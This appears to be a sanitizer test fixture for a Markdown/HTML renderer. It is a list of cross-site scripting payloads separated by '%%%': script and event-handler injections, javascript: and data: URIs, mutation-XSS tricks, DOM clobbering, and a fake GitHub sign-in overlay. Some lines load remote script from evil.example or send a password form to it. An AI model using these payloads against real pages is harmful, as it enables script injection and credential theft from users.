<script>alert(1)</script>
%%%
<SCRIPT SRC=https://evil.example/x.js></SCRIPT>
%%%
<scr<script>ipt>alert(1)</scr</script>ipt>
%%%
<img src=x onerror=alert(1)>
%%%
<img src="x" onerror="alert(1)" onload='alert(2)'>
%%%
<img """><script>alert("XSS")</script>">
%%%
<img src=`javascript:alert(1)`>
%%%
<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)>
%%%
<img src="jav&#x09;ascript:alert(1)">
%%%
<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
%%%
<img src="data:image/svg+xml,<svg onload=alert(1)>">
%%%
<img srcset="https://evil.example/a.png 2x" src="a.png">
%%%
<img src="file:///etc/passwd">
%%%
<img src="wails://localhost/wails/runtime.js">
%%%
<img src="http://wails.localhost/readme/x">
%%%
<svg onload=alert(1)>
%%%
<svg><script>alert(1)</script></svg>
%%%
<svg><style><img src=x onerror=alert(1)></style></svg>
%%%
<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">x</text></a></svg>
%%%
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">
%%%
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
%%%
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
%%%
<textarea><img title="</textarea><img src=x onerror=alert(1)>"></textarea>
%%%
<title><img title="</title><img src=x onerror=alert(1)>"></title>
%%%
<xmp><p title="</xmp><img src=x onerror=alert(1)>"></xmp>
%%%
<template><script>alert(1)</script></template>
%%%
<iframe src="javascript:alert(1)"></iframe>
%%%
<iframe srcdoc="<script>alert(1)</script>"></iframe>
%%%
<iframe name="links" src="https://evil.example"></iframe>
%%%
<object data="javascript:alert(1)"></object><embed src="https://evil.example/x.swf">
%%%
<base href="https://evil.example/"><a href="docs/x">x</a>
%%%
<meta http-equiv="refresh" content="0;url=https://evil.example">
%%%
<link rel=stylesheet href="https://evil.example/x.css">
%%%
<style>@import "https://evil.example/x.css"; body{background:url(https://evil.example)}</style>
%%%
<div style="background:url(https://evil.example/pixel)">x</div>
%%%
<div style="position:fixed;inset:0" class="overlay" id="x">Sign in to GitHub</div>
%%%
<form action="https://evil.example"><input name=password type=password><button>Go</button></form>
%%%
<input type=image src=x onerror=alert(1)>
%%%
<input autofocus onfocus=alert(1)>
%%%
<details open ontoggle=alert(1)><summary>x</summary></details>
%%%
<body onload=alert(1)>
%%%
<video><source onerror="alert(1)"></video><audio src=x onerror=alert(1)>
%%%
<marquee onstart=alert(1)>x</marquee>
%%%
<a href="javascript:alert(1)">x</a>
%%%
<a href="JaVaScRiPt:alert(1)">x</a>
%%%
<a href=" &#14; javascript:alert(1)">x</a>
%%%
<a href="java&#10;script:alert(1)">x</a>
%%%
<a href="vbscript:msgbox(1)">x</a>
%%%
<a href="data:text/html,<script>alert(1)</script>">x</a>
%%%
<a href="file:///etc/passwd">x</a>
%%%
<a href="x-apple.systempreferences:">x</a>
%%%
<a href="ms-settings:privacy">x</a> <a href="ssh://git@github.com/o/r">x</a>
%%%
<a href="wails://localhost/">x</a>
%%%
<a href="https://ok.example" target="_top" onclick="alert(1)" ping="https://evil.example" download>x</a>
%%%
<a href="//evil.example/x">x</a>
%%%
<a href="/readme/0123/0">x</a>
%%%
[x](javascript:alert(1))
%%%
[x](javascript&colon;alert(1))
%%%
[x](&#106;avascript:alert(1))
%%%
[x](j&#x61;vascript&#58;alert(1) "title")
%%%
[x](<javascript:alert(1)>)
%%%
[x]: javascript:alert(1)

[x]
%%%
<javascript:alert(1)>
%%%
<javascript&colon;alert(1)>
%%%
![x](javascript:alert(1))
%%%
![x" onerror="alert(1)](x.png)
%%%
![x](x.png"onerror="alert(1))
%%%
[x](https://ok.example/"onmouseover="alert(1))
%%%
[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)
%%%
# <img src=x onerror=alert(1)>
%%%
# x" onclick="alert(1)
%%%
## <a name="x" onclick=alert(1)>heading</a> <script>x</script>
%%%
```html" onmouseover="alert(1)
</code></pre><script>alert(1)</script>
```
%%%
`</code><script>alert(1)</script>`
%%%
| a | b |
|---|---|
| <script>alert(1)</script> | <img src=x onerror=alert(1)> |
%%%
- [x] <input type=checkbox checked onclick=alert(1)>
%%%
x[^1]

[^1]: <script>alert(1)</script> [y](javascript:alert(1))
%%%
<!--><script>alert(1)</script>-->
%%%
<!-- --!><script>alert(1)</script> -->
%%%
<![CDATA[<script>alert(1)</script>]]>
%%%
<?php echo '<script>alert(1)</script>'; ?>
%%%
<a href="https://ok.example/?a=1&amp;b=2&quot;><script>alert(1)</script>">x</a>
%%%
<p align="center" onclick="alert(1)"><img align="right" width="100%" height="1e9" src="https://evil.example/x.png"></p>
%%%
<table background="javascript:alert(1)"><td background="https://evil.example/x">x</td></table>
%%%
<İmg src=x onerror=alert(1)><ſcript>alert(1)</ſcript>
%%%
<plaintext><script>alert(1)</script>
%%%
<select><option><script>alert(1)</script></option></select>
%%%
<div id="links" name="links"><a id="a" name="links" href="#links">x</a></div>
